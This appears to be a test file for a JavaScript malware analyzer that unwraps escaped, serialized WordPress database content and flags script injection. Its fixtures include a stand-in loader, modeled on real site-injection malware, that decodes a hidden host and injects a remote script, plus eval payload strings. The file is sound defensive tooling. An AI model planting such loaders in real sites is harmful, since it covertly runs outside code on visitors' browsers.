import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { analyzeSync as analyze } from '../src/index.js';

// Script found in a WordPress database comes out of a dump the way MySQL stores it: quotes, backslashes and
// line breaks written as backslash escapes, often inside PHP serialize() output such as a widget's content.
const escapeLikeMysql = (text) => text.replace(/[\\"'\r\n\0]/g, (char) => ({ '\\': '\\\\', '"': '\\"', "'": "\\'", '\r': '\\r', '\n': '\\n', '\0': '\\0' })[char]);
const serializedString = (text) => `s:${Buffer.byteLength(text, 'utf8')}:"${text}";`;
const widget = (content) => `a:1:{${serializedString('content')}${serializedString(content)}}`;

// Harmless stand-ins for a loader: one plain, one with single quotes, a regex escape and a doubled backslash.
const LOADER = '!function(e,t){var r=Math.floor(Date.now()/1e3);if(!document.referrer)return;let a=atob("ZXhhbXBsZS5jb20=");(t=e.createElement("script")).type="text/javascript",t.async=!0,t.src="https://"+a+"/event.min.js?v="+r,e.getElementsByTagName("head")[0].appendChild(t)}(document);';
const SECOND = "var s = document.createElement('script');\nvar path = 'C:\\\\temp';\nif (/\\.example\\.com$/.test(location.host)) s.src = 'https://cdn.example.com/x.js?' + Date.now();\ndocument.head.appendChild(s);";

const serialized = `a:2:{i:16;${widget(`<script>\r\n${LOADER}\r\n</script>`)}i:17;${widget(`<script type="text/javascript">\r\n${SECOND}\r\n</script>`)}}`;
const stored = escapeLikeMysql(serialized);
const plainPage = `<script>${LOADER}</script><script>${SECOND}</script>`;

const ids = (report) => report.findings.map((finding) => finding.id).sort();
const counts = (report) => Object.fromEntries(report.findings.map((finding) => [finding.id, finding.evidence.occurrences.length]));
const sameAnalysis = (actual, expected) => {
  assert.deepEqual(ids(actual), ids(expected));
  assert.deepEqual(counts(actual), counts(expected));
  assert.deepEqual(actual.indicators, expected.indicators);
  assert.equal(actual.input.scripts, expected.input.scripts);
};

test('escaped and serialized database text is unwrapped and reads like the scripts it holds', () => {
  const report = analyze(stored);
  assert.equal(report.metadata.parsed, true);
  assert.equal(report.input.kind, 'html');
  assert.equal(report.input.scripts, 2);
  assert.deepEqual(report.input.unwrapped, { rounds: 1, serialized: true, cutAtStart: false, cutAtEnd: false });
  assert.ok(report.verdict.reasons.some((reason) => /unwrapped/i.test(reason)), report.verdict.reasons.join(' | '));
  sameAnalysis(report, analyze(plainPage));
  assert.ok(ids(report).includes('script-injection'));
  assert.ok(report.indicators.domains.includes('cdn.example.com'));
  // Unescaping is one pass: the doubled backslash and the regex escape come out as written in the script.
  assert.ok(report.deobfuscated.code.includes("'C:\\\\temp'"), report.deobfuscated.code);
  assert.ok(report.deobfuscated.code.includes('/\\.example\\.com$/'), report.deobfuscated.code);
  assert.equal(report.metadata.sourceBytes, Buffer.byteLength(stored, 'utf8'));
});

test('positions refer to the escaped text as it was given', () => {
  const report = analyze(stored);
  const occurrences = report.findings.flatMap((finding) => finding.evidence.occurrences);
  assert.ok(occurrences.length >= 3);
  for (const occurrence of occurrences) {
    const given = stored.slice(occurrence.start, occurrence.end);
    const unescaped = given.replace(/\\(["'\\nr0])/g, (match, char) => ({ n: '\n', r: '\r', 0: '\0' })[char] ?? char);
    assert.equal(unescaped.replace(/\s+/g, ' ').slice(0, 160), occurrence.snippet);
    // The dump is a single line: every escaped line break is still two characters on it.
    assert.equal(occurrence.line, 1);
    assert.equal(occurrence.column, occurrence.start);
  }
  for (const item of report.decodedStrings) {
    assert.equal(stored.slice(item.location.start, item.location.end), item.value);
  }
});

test('a dump cut in the middle of one script and before the end of another still yields both', () => {
  const from = stored.indexOf(escapeLikeMysql(LOADER).slice(0, 40));
  const to = stored.lastIndexOf('\\r\\n</script>');
  const cut = stored.slice(from, to);
  assert.ok(!cut.startsWith('<script'));
  const report = analyze(cut);
  assert.equal(report.metadata.parsed, true, report.metadata.diagnostics.join(' | '));
  assert.equal(report.input.scripts, 2);
  assert.deepEqual(report.input.unwrapped, { rounds: 1, serialized: true, cutAtStart: true, cutAtEnd: true });
  sameAnalysis(report, analyze(plainPage));
  assert.match(report.deobfuscated.code, /^\/\/ <script> cut off at the start, line 1\n/);
  assert.ok(report.verdict.reasons.some((reason) => /starts inside a script/i.test(reason)));
  assert.ok(report.verdict.reasons.some((reason) => /ends inside a script/i.test(reason)));
  assert.equal(report.verdict.confidence, 'medium');
});

test('escaped markup is no longer read as a page without scripts', () => {
  const page = escapeLikeMysql(`<script type="text/javascript">\r\n${SECOND}\r\n</script>`);
  const report = analyze(page);
  assert.equal(report.input.scripts, 1);
  assert.ok(report.input.unwrapped);
  assert.equal(report.input.unwrapped.serialized, false);
  sameAnalysis(report, analyze(`<script type="text/javascript">${SECOND}</script>`));
});

test('an escaped script with no markup around it is read as JavaScript', () => {
  const report = analyze(escapeLikeMysql(SECOND));
  assert.equal(report.input.kind, 'javascript');
  assert.ok(report.input.unwrapped);
  sameAnalysis(report, analyze(SECOND));
});

test('text escaped twice is unwrapped twice', () => {
  const report = analyze(escapeLikeMysql(stored));
  assert.equal(report.input.unwrapped.rounds, 2);
  sameAnalysis(report, analyze(plainPage));
});

test('code that already reads is never unwrapped', () => {
  for (const source of [
    'var a = "say \\"hi\\"\\n"; fetch("https://example.com/a?q=" + a);',
    '<script>var a = "x\\"y"; fetch("https://example.com/a");</script><p>ok</p>',
    '<?php echo "<script>var a = \\"x\\";</script>"; ?>',
  ]) {
    const report = analyze(source);
    assert.equal(report.input.unwrapped, undefined, source);
  }
  // Unescaping would turn the written-out closing tags into real ones and split one good script into
  // several broken ones: more chunks that parse, but not a better reading.
  const writes = analyze('<script>document.write(\'<script>a()<\\/script><script>b()<\\/script><script>c()<\\/script>\'); var s = "x\\n"; fetch("https://example.com/a");</script>');
  assert.equal(writes.input.unwrapped, undefined);
  assert.equal(writes.input.scripts, 1);
  assert.equal(writes.metadata.parsed, true);
  assert.ok(ids(writes).includes('network-request'));
  // A correctly unwrapped script with escapes in its own strings is not unwrapped a second time.
  const once = analyze(escapeLikeMysql('<script>var t = "a\\"b\\n"; document.write("<p>" + t + "<\\/p>");</script>'));
  assert.equal(once.input.unwrapped?.rounds, 1);
  assert.equal(once.metadata.parsed, true);
  // Broken JavaScript that escaping does not explain stays broken JavaScript.
  const broken = analyze('var a = "x\\"y"; var b = (;');
  assert.equal(broken.input.unwrapped, undefined);
  assert.equal(broken.metadata.parsed, false);
});

test('source that could not be parsed is risk unknown, not none', () => {
  const broken = analyze('var x = (;');
  assert.equal(broken.metadata.parsed, false);
  assert.equal(broken.risk, 'unknown');
  assert.equal(broken.score, 0);
  // A page where one script reads and finds nothing, and another does not parse, was not fully checked either.
  assert.equal(analyze('<script>var a = 1;</script><script>var b = (;</script>').risk, 'unknown');
  // What the readable part shows is still reported as it is.
  const partial = analyze('<script>fetch("https://example.com/a");</script><script>var b = (;</script>');
  assert.equal(partial.metadata.parsed, false);
  assert.notEqual(partial.risk, 'unknown');
  assert.notEqual(partial.risk, 'none');
  // Code that parses and matches nothing is still none.
  assert.equal(analyze('var a = 1;').risk, 'none');
});

test('a cut-off script that does not parse is reported, not skipped', () => {
  const report = analyze(escapeLikeMysql(`t.src = "https://" + (a\r\n</script>\r\n<script>\r\n${SECOND}\r\n</script>`));
  assert.ok(report.input.unwrapped);
  assert.equal(report.input.scripts, 2);
  assert.equal(report.metadata.parsed, false);
  assert.ok(report.metadata.diagnostics.some((line) => /cut off at the start/.test(line)), report.metadata.diagnostics.join(' | '));
  assert.ok(ids(report).includes('script-injection'));
});

test('a stored script fragment with only a closing tag is analyzed', () => {
  const report = analyze(String.raw`eval(\"alert(1)\");</script>`);
  assert.equal(report.input.unwrapped?.cutAtStart, true);
  assert.ok(ids(report).includes('dynamic-code-execution'));
});

test('unwrapping another script does not change a script that already parses', () => {
  const source = String.raw`<script>window["\\u0065val"]("payload");</script><script>console.log(\"ok\");</script>`;
  const report = analyze(source);
  assert.ok(!ids(report).includes('dynamic-code-execution'));
  assert.equal(report.metadata.parsed, false);
});

const cli = fileURLToPath(new URL('../bin/jsdecoder.js', import.meta.url));
const run = (input) => spawnSync(process.execPath, [cli, 'analyze', '-'], { input, encoding: 'utf8', timeout: 10_000 });

test('the CLI says the input was unwrapped', () => {
  const result = run(stored);
  assert.equal(result.status, 0, result.stderr);
  assert.match(result.stdout, /^Unwrapped: /m);
  assert.match(result.stdout, /script-injection/);
});

test('the CLI does not call source it could not parse risk none', () => {
  const result = run('var x = (;');
  assert.equal(result.status, 0, result.stderr);
  assert.doesNotMatch(result.stdout, /^Risk: none/m);
  assert.match(result.stdout, /^Risk: unknown/m);
  assert.match(result.stdout, /could not be parsed/);
});
